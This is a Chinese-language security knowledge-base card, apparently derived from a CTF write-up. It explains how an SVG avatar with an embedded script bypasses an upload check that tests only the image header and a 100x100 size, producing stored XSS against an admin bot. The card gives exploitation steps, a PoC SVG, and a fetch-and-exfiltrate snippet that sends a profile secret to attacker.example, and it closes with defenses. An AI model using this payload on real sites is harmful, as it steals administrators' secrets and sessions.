---
id: web-generic-file-upload-svg-avatar-image-header-dimension-check-xss
title: 头像上传只校验图片文件头与 100x100 尺寸时用 SVG 过关：根元素声明 100px 并内嵌 base64 PNG，<script> 在管理员直接访问头像 URL 时同源执行并 fetch 个人页外带 secret
type: scenario
domain: web
path: web/generic/file-upload
technique: svg-avatar-image-header-dimension-check-admin-xss
tags:
- xss
- file-upload
- svg
- stored-xss
- admin-bot
- header-check
- polyglot
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1346
  verified_at: '2026-12-17T04:36:36+08:00'
  notes: '已对照原文全文与15张图片核对：上传校验文件头+100x100尺寸、HTML上传后返回 Content-Type: image/jpeg（图05）、SVG根元素 width=100px height=100px 并内嵌 base64 PNG、<script> 本地127.0.0.1/gen.svg弹窗（图11）、管理员访问头像URL回连 nc 收到 secret 片段且 Referer 为 /avatar/.../gen.svg、UA HeadlessChrome（图12）均与原文一致；无版本信息未设 versions；未执行 PoC。dedup_review 与已有 SVG 上传基础卡差异（本卡为文件头+尺寸校验绕过）成立。'
url: /docs/web/generic/file-upload/web-generic-file-upload-svg-avatar-image-header-dimension-check-xss/
draft: false
kb_aliases:
- SVG 头像上传 XSS
- 图片头与尺寸校验绕过 SVG
- 100x100 图片校验 SVG
- 内嵌 base64 PNG 的 SVG XSS
- 管理员访问头像 SVG
- svg 文件头校验 XSS
---

## 一句话结论

上传接口只校验「文件头是图片 + 尺寸 100x100」、不限制后缀，且服务端按文件头/格式决定响应的 Content-Type 时，可以上传 SVG（合法的图片格式）：SVG 根元素声明 100px×100px 即可通过尺寸校验（原文示例还内嵌了 base64 PNG），而里面的 `<script>` 在管理员（或管理员机器人）直接打开上传后 URL 时于同源执行，进而 fetch 同源的仅管理员可见页面并把 secret 外带。

## 原理

- **校验的是"像图片"而不是"是位图"**：常见上传校验（getimagesize/魔数/尺寸检查）会接受"能被识别为图片且宽高符合"的文件。SVG 是用 XML 描述的矢量图片，根元素可直接写 `width="100px" height="100px"`；原文示例 SVG 还内嵌了一张 `data:image/png;base64,...` 的位图。原文只说明上传要求"文件头必须是图片格式，且图片尺寸为 100x100"，未展开服务端具体校验实现；从结果看 SVG 能通过该校验（推测图片解析器把 SVG 识别为图片并按根元素 width/height 读取尺寸）。
- **服务端按文件头决定解析/返回类型**：上传 HTML 文件后访问会发现服务器把它当图片返回（原文观察：响应 `Content-Type: image/jpeg`），说明响应内容类型来自文件内容识别而不是后缀。想要"被当图片放行 + 被浏览器当文档执行脚本"，需要一种同时是图片又能携带脚本的格式——SVG 正好满足：SVG 基于 XML，标准中定义了 `<script>` 元素，事件属性（`onload`/`onclick`）也可用。
- **顶层导航执行脚本**：浏览器把 SVG 作为顶层文档打开（`image/svg+xml`）时会执行其中脚本，且运行在上传文件所在源（与站点同源），可读取同源 Cookie、调用同源接口、读取同源页面。
- **同源读取管理员私有数据**：题目中管理员会话能看到的个人资料页里有 secret 字段；管理员机器人访问攻击者提交的 SVG URL 时，脚本以同源身份 `fetch('/profile')` 读取该页 HTML，正则取出 secret 字段值后用 `new Image().src` 外带，回连请求中直接出现 `secret" value="..."` 的匹配片段。
- **为什么是 SVG 而不是 HTML 后缀**：HTML 上传后被当作 image/* 返回，浏览器不按 HTML 解析；而 SVG 上传后被当作 SVG 渲染，脚本照常执行。这是"图片解析器"与"脚本执行"的交叉点。

## 触发条件

- 上传点校验文件头为图片并要求固定尺寸（如 100x100），扩展名不限或允许 `.svg`，且不校验 SVG 内部脚本/外部引用。
- 上传文件可被同源 URL 直接访问（如 `/avatar/<hash>/gen.svg`），响应不强制 `Content-Disposition: attachment`、未放独立沙箱域，也没有 CSP 禁止内联脚本。
- 存在让管理员/机器人访问攻击者给定 URL 的入口（举报、反馈、审核等），管理员浏览器会以顶层导航方式打开该 URL。
- 管理员会话能访问到值得偷的同源页面/接口（如带 secret 的个人资料页）。

## 利用步骤

1. 抓包测试上传点：确认校验项（文件头、尺寸 100x100、是否限制后缀）以及上传后访问文件的响应 Content-Type 是否由文件内容决定（原文上传 HTML 后得到 `Content-Type: image/jpeg`）。
2. 构造 SVG：根元素 `width="100px" height="100px"`（满足尺寸校验），可像原文示例那样内嵌 `data:image/png;base64,...` 的 `<image>`，并加入 `<script>`。
3. 本地验证：直接打开生成的 SVG（原文在 `http://127.0.0.1/gen.svg` 弹 `alert(1)`）。
4. 替换脚本为取 secret 的外带逻辑：`fetch('/profile')` → 正则匹配 `secret(.*)>` 一类的特征 → `new Image().src='//attacker/?'+匹配结果`。
5. 上传后拿到 SVG 的绝对 URL，提交给能让管理员访问的入口；等待回连。原文监听端收到的请求为 `GET /?secret%22%20value=%22<secret>%22%3E`，Referer 是上传的 `/avatar/.../gen.svg`，User-Agent 为 HeadlessChrome。

## PoC

SVG 骨架（内嵌 base64 图 + `<script>`；base64 数据省略）：

```xml
<?xml version="1.0" encoding="UTF-8" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg version="1.1" id="Layer_1" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"
     x="0px" y="0px" width="100px" height="100px" viewBox="0 0 751 751" xml:space="preserve">
  <image id="image0" width="751" height="751" x="0" y="0"
    href="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAu8AAALvCAIAAABa4bwGAAAAIGNIUk0AAHomAACAhAAA+gAAAIDo" />
  <script>alert(1)</script>
</svg>
```

取 secret 的外带脚本（示意）：

```js
fetch('/profile').then(r => r.text()).then(t => {
  new Image().src = '//attacker.example/?' + /secret(.*)>/.exec(t)[0];
});
```

## 变体与关联

- 变体：把 `<script>` 换成 `onload=`/`<animate onbegin>`/`<a xlink:href="javascript:...">`；用 `<foreignObject>` 嵌入 HTML；用 SVG 根元素 `width/height` 声明 100x100 通过尺寸校验（原文示例 SVG 内嵌 base64 PNG，可作为"需要内嵌位图"时的构造参考）。
- 关联：[[web-generic-file-upload-svg-inline-script-stored-xss]]（SVG 上传同源脚本执行的基础卡）、[[content-type-confusion-html-xss-upload]]（后缀与 Content-Type 错位）、[[web-generic-file-upload-mime-sniffing-no-content-type-xss]]。
- 边界：服务端把上传文件放独立域、强制 `Content-Disposition: attachment`、禁止 SVG 或对 SVG 做标签清洗时失效；若管理员只在 `<img>` 中引用该图片而不顶层导航打开，现代浏览器不执行 SVG 内脚本。

## 检测与防御

- 上传校验：只允许真实位图（JPEG/PNG/GIF/WebP）并做解码/重编码后再落盘，禁止 SVG；确需支持 SVG 时用白名单清洗（去 `<script>`、事件属性、外部引用）。
- 响应头：用户上传内容强制 `Content-Disposition: attachment` + `X-Content-Type-Options: nosniff`，放到无 Cookie 的独立域名；对用户文件加 `Content-Security-Policy: sandbox`。
- 管理员访问入口做 URL 白名单/域名限制，不让机器人直接打开用户上传文件。
- 检测：上传目录出现含 `<script>`/`onload` 的 SVG、管理员访问头像 URL 的请求、头像 SVG 页面发起的同源 `fetch('/profile')` 及可疑外带请求。
